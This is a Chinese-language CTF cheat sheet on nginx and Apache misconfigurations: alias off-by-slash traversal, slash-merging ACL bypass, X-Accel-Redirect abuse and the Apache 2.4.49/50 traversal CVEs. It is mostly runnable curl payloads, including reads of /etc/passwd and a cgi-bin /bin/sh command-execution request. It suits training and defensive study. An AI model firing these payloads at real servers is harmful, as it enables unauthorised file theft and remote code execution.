---
title: CTF Web - Nginx/Apache 配置缺陷：alias 越界、路径穿越与代理错配
categories: ["web"]
topics:
  - Nginx alias off-by-slash
  - merge_slashes 与规范化
  - Apache CVE-2021-41773/42013
  - mod_proxy 与 Location 匹配
  - .htaccess 与备份泄露
  - internal redirect
signals:
  - "nginx"
  - "Apache/2.4.49"
  - "alias"
  - ".htaccess"
  - "路径穿越"
  - "403 Forbidden"
load_when: 目标为 nginx/Apache 静态目录、出现 alias/403/版本 2.4.49、或需要绕过 location/目录 ACL 读写文件时加载。
---
# Nginx/Apache 配置缺陷：alias 越界、路径穿越与代理错配

> **适用版本**: nginx 1.x（`alias`、`merge_slashes`、`internal`、`X-Accel-Redirect`）；Apache httpd 2.4.x（2.4.49/2.4.50 受影响于 CVE-2021-41773/42013）；mod_alias、mod_proxy、mod_rewrite、mod_cgi
> **最后更新**: 2026-12-03
> **覆盖**: alias 尾斜杠越界、merge_slashes 关闭后的 location 绕过、internal/X-Accel-Redirect、Apache 穿越 CVE、.htaccess 与备份文件、代理层规范化错配
> **参考**: 见文末「参考来源」

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 静态资源在 `/static/xxx` 可读，但 `/static../app/db.php` 之类带点段前缀的路径也能读。
- `Server: nginx` 且存在 `alias` 目录映射；或 `Server: Apache/2.4.49`（2.4.50）、`mod_cgi` 开启。
- `.htaccess`、`.htpasswd`、`index.php~`、`.git/config` 返回 200 或 403（403 也说明文件存在）。
- 访问 `/admin//`、`/admin/..;/`、`/%2e%2e/` 得到与 `/admin/` 不同的响应。
- 报错页/调试页泄露 `DocumentRoot`、`alias` 目标路径、`proxy_pass` 上游。
- 反代后面挂 Java/PHP 应用，且路径被上游二次解析（`..;/`、`.php/` 常见）。

### 5 分钟检查清单

```bash
# 1) 指纹与版本
curl -sI https://t.example/ | grep -iE '^server|^x-powered-by'
# 2) alias 越界快速探测（必须禁用路径规范化）
for p in 'static..' 'assets..' 'static..%2f' 'static%2e%2e%2f'; do
  curl -s -o /dev/null -w "%{http_code} $p\n" --path-as-is "https://t.example/$p/app/db.php"; done
# 3) merge_slashes / 规范化差异
curl -s -o /dev/null -w '%{http_code}\n' --path-as-is 'https://t.example/admin//'
curl -s -o /dev/null -w '%{http_code}\n' --path-as-is 'https://t.example//admin'
# 4) Apache 2.4.49/50 穿越（无 --path-as-is 会被 curl 自己规范化掉）
curl -s --path-as-is 'http://t.example/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd'
# 5) 备份与配置泄露
for f in .htaccess .htpasswd web.config .git/config app.js.bak index.php~; do
  curl -s -o /dev/null -w "%{http_code} $f\n" "https://t.example/$f"; done
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `/static../` 能读到父目录文件 | `location /static { alias .../; }` 缺尾斜杠（off-by-slash） |
| `/admin//` 与 `/admin/` 行为不同 | `merge_slashes off` 或上游未合并，location 被绕过 |
| `/.htaccess` 返回 403 而非 404 | AllowOverride/目录 ACL 拒绝但不隐藏，可侧信道枚举 |
| 2.4.49 上 `/.%2e/` 返回 200 二进制 | CVE-2021-41773 路径穿越 |
| 2.4.50 上 `%%32%65` 才通 | CVE-2021-42013 修复绕过 |
| 403 路径加 `/` 或 `%2f` 变 200 | 目录索引/尾斜杠匹配差异 |

## 核心知识点

### 1. Nginx location 匹配与 alias 拼接

`location` 按「精确 `=` → 前缀最长 → 正则 `~`」顺序命中；`alias` 会**用目标路径替换掉命中的前缀**，而 `root` 只是拼接。因此：

```nginx
location /assets {          # 缺尾斜杠
    alias /var/www/webapp/static/;
}
```

请求 `GET /assets../app/db.php`：前缀 `/assets` 命中，替换后得到 `/var/www/webapp/static/../app/db.php`，即 `/var/www/webapp/app/db.php` —— 读到 webroot 外的文件。修复：`location /assets/`（补斜杠），或用 `root` 而不是 `alias`。对照：Apache 的 `Alias "/image"` 只匹配完整路径段（不命中 `/imagefoo.gif`），故 alias 越界主要是 nginx 的问题；httpd 的风险在 `%2e` 规范化（见 §4）。

### 2. 路径规范化与 merge_slashes

nginx 在 location 匹配前会规范化 URI（解 `%XX`、合并 `/../`），但**不会把 `assets..` 当成 `..`**——off-by-slash 正是利用「点段与名字粘连」躲过规范化。`merge_slashes on`（默认）把连续 `/` 合并；设为 `off` 后 `/foo//bar` 原样参与匹配：

| 指令/行为 | 默认 | 风险 |
| --- | --- | --- |
| `merge_slashes` | on | off 时 `//admin` 可能不匹配 `location /admin` 或命中别的段 |
| `%2f` 解码时机 | 匹配前 | 解码后命中敏感 location，或反之绕过 |
| `try_files` 回退 | 按配置 | 回退到 `.php` 时产生 path-info 注入 |

### 3. internal 与 X-Accel-Redirect

`location /files/ { internal; }` 只允许 nginx 内部跳转（`error_page`、`X-Accel-Redirect`）访问。若上游（PHP/Java）把用户可控值放进 `X-Accel-Redirect` 响应头，就能读 `internal` 保护的静态文件；判定：直接 GET 返回 404，而通过某个下载接口返回内容。

### 4. Apache CVE-2021-41773 / 42013

httpd 2.4.49 的路径规范化有缺陷：编码点 `%2e` 不被正确折叠，`/.%2e/` 可穿越到 DocumentRoot 之外；若目标目录 `Require all granted` 且开了 `mod_cgi`，可直接执行 `/bin/sh` 拿 RCE。2.4.50 的修复只处理了单次编码，双写 `%%32%65`（即 `%2e` 的二次编码）仍可穿越；2.4.51 才完整修复。

### 5. mod_proxy 与 Location 匹配优先级

`ProxyPass /app http://127.0.0.1:8080/` 把前缀剥离后转发。`<Location>` 是按 URL 匹配的 ACL，`<Directory>` 按文件系统路径匹配——两者对「规范化后的 URL」理解不同。反代把 `%2f`、`..;`、重复斜杠原样透传时，后端解析器与前端看到的是两条不同路径，这就是代理错配类走私/绕过。

### 6. 判定表：变体与命中条件

| Payload | 命中条件 | 预期响应 |
| --- | --- | --- |
| `/static../app/db.php` | alias 缺尾斜杠 | 200 文件内容 |
| `/static..%2fapp/` | 后端解码 `%2f` | 200 或 400 |
| `/admin//` | `merge_slashes off` | 200 绕过 ACL |
| `/.%2e/.%2e/etc/passwd` | Apache 2.4.49 | 200 文本 |
| `/cgi-bin/%%32%65%%32%65/...` | Apache 2.4.50 | 200 |
| `/x.php/../../etc/passwd` | path-info 未校验 | 视 PHP-FPM 配置 |

## 攻击链与解题流程

### Step 1：指纹与配置嗅探

```bash
curl -sI https://t.example/            # Server / X-Powered-By
curl -s https://t.example/nope        # 404 页模板可能泄露 nginx 版本
curl -s --path-as-is 'https://t.example/.%2e/' -o /dev/null -w '%{http_code}\n'
```

失败分支：版本被 `server_tokens off` 隐藏 → 转行为探测（Step 2）。

### Step 2：alias off-by-slash 探测

```bash
# 已知 /static/ 存在，逐级上跳
for n in 1 2 3; do
  p=$(printf '../%.0s' $(seq $n))
  curl -s --path-as-is "https://t.example/static..%2f${p}etc/passwd" -o /tmp/o.$n -w "$n %{http_code} %{size_download}\n"
done
```

前提：存在 `alias` 且 location 缺尾斜杠。失败分支：返回 400/404 → 该段不匹配，改试其它静态目录（`/assets`、`/img`、`/upload`）。

### Step 3：merge_slashes / 规范化绕过

```bash
# 若 ACL 只挡 /admin，试试这些等价写法
for u in '/admin//' '//admin' '/./admin' '/%2e/admin' '/admin/.' ; do
  curl -s -o /dev/null -w "%{http_code} $u\n" --path-as-is "https://t.example$u/flag"; done
```

前提：前端 nginx 与后端对路径规范化的理解不同。判据：命中时状态码/体长与正常 403 明显不同。

### Step 4：Apache 穿越与 CGI 执行

```bash
# CVE-2021-41773：读文件
curl -s --path-as-is 'http://t.example/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd' | head
# 有 mod_cgi 时可打命令执行（把 payload 写到 /tmp 再经 cgi-bin 触发）
curl -s --path-as-is --data 'echo Content-Type: text/plain; echo; id' \
  'http://t.example/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh'
```

前提：2.4.49（或 2.4.50 用 `%%32%65` 变体）、目标目录未 `Require all denied`。失败分支：403 → 目录 ACL 拦截；404 → 版本不符或 `cgi-bin` 不存在。

### Step 5：配置/备份泄露拿源码

```bash
for f in .htaccess .htpasswd .git/HEAD .svn/entries index.php.swp www.zip; do
  curl -s -o /dev/null -w "%{http_code} %{size_download} $f\n" "https://t.example/$f"; done
```

拿到 `.htaccess` 就能知道 `RewriteRule`、`Require`、`SetHandler` 规则，从而反推可绕过的路径；拿到源码则直接找下一跳。

### Step 6：internal 资源与 X-Accel-Redirect

```bash
curl -s https://t.example/files/secret.txt            # 期望 404（internal）
curl -s 'https://t.example/download?file=/files/secret.txt'   # 若应用把它塞进 X-Accel-Redirect
```

前提：应用存在「根据参数设置响应头」的逻辑（文件下载、图片代理）。验证：对比直接访问与间接访问的状态码/体长。

## 常见变体与绕过

- **`..;/`（分号路径参数）**：Tomcat/Spring 把 `;` 后当矩阵参数，nginx 当普通字符 → `/admin/..;/flag` 同时满足两边。
- **双重编码**：`%252e%252e%252f`，一层解码后仍是 `%2e`，第二层由后端解。
- **反斜杠**：Windows 上 `..\` 与 `../` 等价，Apache/nginx 在 Win 版处理不一致。
- **尾随点/空格**：Windows 文件名归一化（`file.php.`、`file.php `）可绕过扩展名黑名单。
- **`X-Accel-Redirect` 注入**：值里带 `%0d%0a` 或绝对路径读 internal。
- **`try_files` + PHP path-info**：`/index.php/../../etc/passwd` 由 FPM 解析 `PATH_INFO`。
- **`.htaccess` 覆盖**：`AllowOverride All` 下上传 `.htaccess` 可开 `AddType application/x-httpd-php .jpg`。
- **大小写/多重扩展**：`shell.pHp`、`shell.php.jpg`，配合 `AddHandler` 匹配。

## 工具与脚本模板

### curl 批量变体探测

```bash
#!/usr/bin/env bash
base='https://t.example'
for v in '' '/' '//' '/.' '%2e/' '..%2f' '%252e%252e%252f' '..;/'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "$base/admin${v}flag")
  echo "$code  /admin${v}flag"
done
```

### ffuf 带编码变体

```bash
ffuf -u "https://t.example/FUZZ" -w paths.txt -mc all -fs 0 \
     -e .bak,.old,~,/.git/HEAD --enc FUZZ:urlencode
```

### 本地复现 nginx off-by-slash

```bash
docker run --rm -p 8080:80 -v "$PWD/conf.d:/etc/nginx/conf.d:ro" \
  -v "$PWD/www:/var/www:ro" nginx:1.25-alpine
# conf.d/default.conf: location /assets { alias /var/www/static/; }
curl -s --path-as-is 'http://127.0.0.1:8080/assets../secret.txt'
```

### Apache 版本验证

```bash
curl -sI http://t.example/ | grep -i '^server: Apache/2\.4\.\(49\|50\)'
```

## 易错点与验证

| 易错点 | 如何确认假设 |
| --- | --- |
| 用浏览器/curl 默认行为发 `..` 被本地规范化 | 必须加 `--path-as-is`，否则请求根本没到服务端 |
| 把 403 当成「不存在」 | 403 往往说明命中但有 ACL，换编码/路径再试 |
| 以为 alias 一定可越界 | 需同时满足：location 无尾斜杠、alias 有尾斜杠、目标文件权限可读 |
| 忽略 `merge_slashes` 默认值 | 默认 on，`//` 已被合并；只有显式 off 才有差异 |
| 41773 payload 用在 2.4.50 | 2.4.50 需双编码 `%%32%65`；先确认版本 |
| 只看状态码判断穿越成功 | 比体内容/长度，很多站点对任意路径都回 200 软 404 |

## 进阶方向

- Orange Tsai「Breaking Parser Logic」：不同层对同一 URL 的规范化差异是 0day 的通用母题。
- nginx `rewrite` 二次解码：`rewrite ^/api/(.*)$ /v1/$1` 后再匹配 location。
- `proxy_pass` 尾斜杠语义（有 `/` 剥前缀、无 `/` 保留全路径）导致的上游路径混淆。
- Apache `mod_rewrite` 替换串注入（CVE-2024-38475 一族），把 URL 映射到不该可达的文件系统路径。
- 容器/编排层（Ingress Controller）生成的 nginx 配置同样可能有 alias/location 缺陷。

## 参考来源

- [nginx: ngx_http_core_module（alias/root/location/merge_slashes）](https://nginx.org/en/docs/http/ngx_http_core_module.html) — 访问于 2026-12-03
- [Apache HTTP Server 2.4 Vulnerabilities](https://httpd.apache.org/security/vulnerabilities_24.html) — 访问于 2026-12-03
- [Qualys: Apache HTTP Server Path Traversal & RCE (CVE-2021-41773 / CVE-2021-42013)](https://blog.qualys.com/vulnerabilities-threat-research/2021/10/27/apache-http-server-path-traversal-remote-code-execution-cve-2021-41773-cve-2021-42013) — 访问于 2026-12-03
- [oss-security: Apache 2.4.60 mod_rewrite 相关问题披露](https://www.openwall.com/lists/oss-security/2024/07/01/8) — 访问于 2026-12-03
- [Nginx alias traversal (off-by-slash)](https://davidhamann.de/2022/08/14/nginx-alias-traversal/) — 访问于 2026-12-03
- [Orange Tsai: Breaking Parser Logic (Black Hat USA 2018)](https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf) — 访问于 2026-12-03
- [Apache: mod_alias（Alias/Redirect 指令）](https://httpd.apache.org/docs/2.4/mod/mod_alias.html) — 访问于 2026-12-03
- [Apache: mod_proxy（ProxyPass 及尾斜杠语义）](https://httpd.apache.org/docs/2.4/mod/mod_proxy.html) — 访问于 2026-12-03
- [Apache: .htaccess 使用说明](https://httpd.apache.org/docs/2.4/howto/htaccess.html) — 访问于 2026-12-03
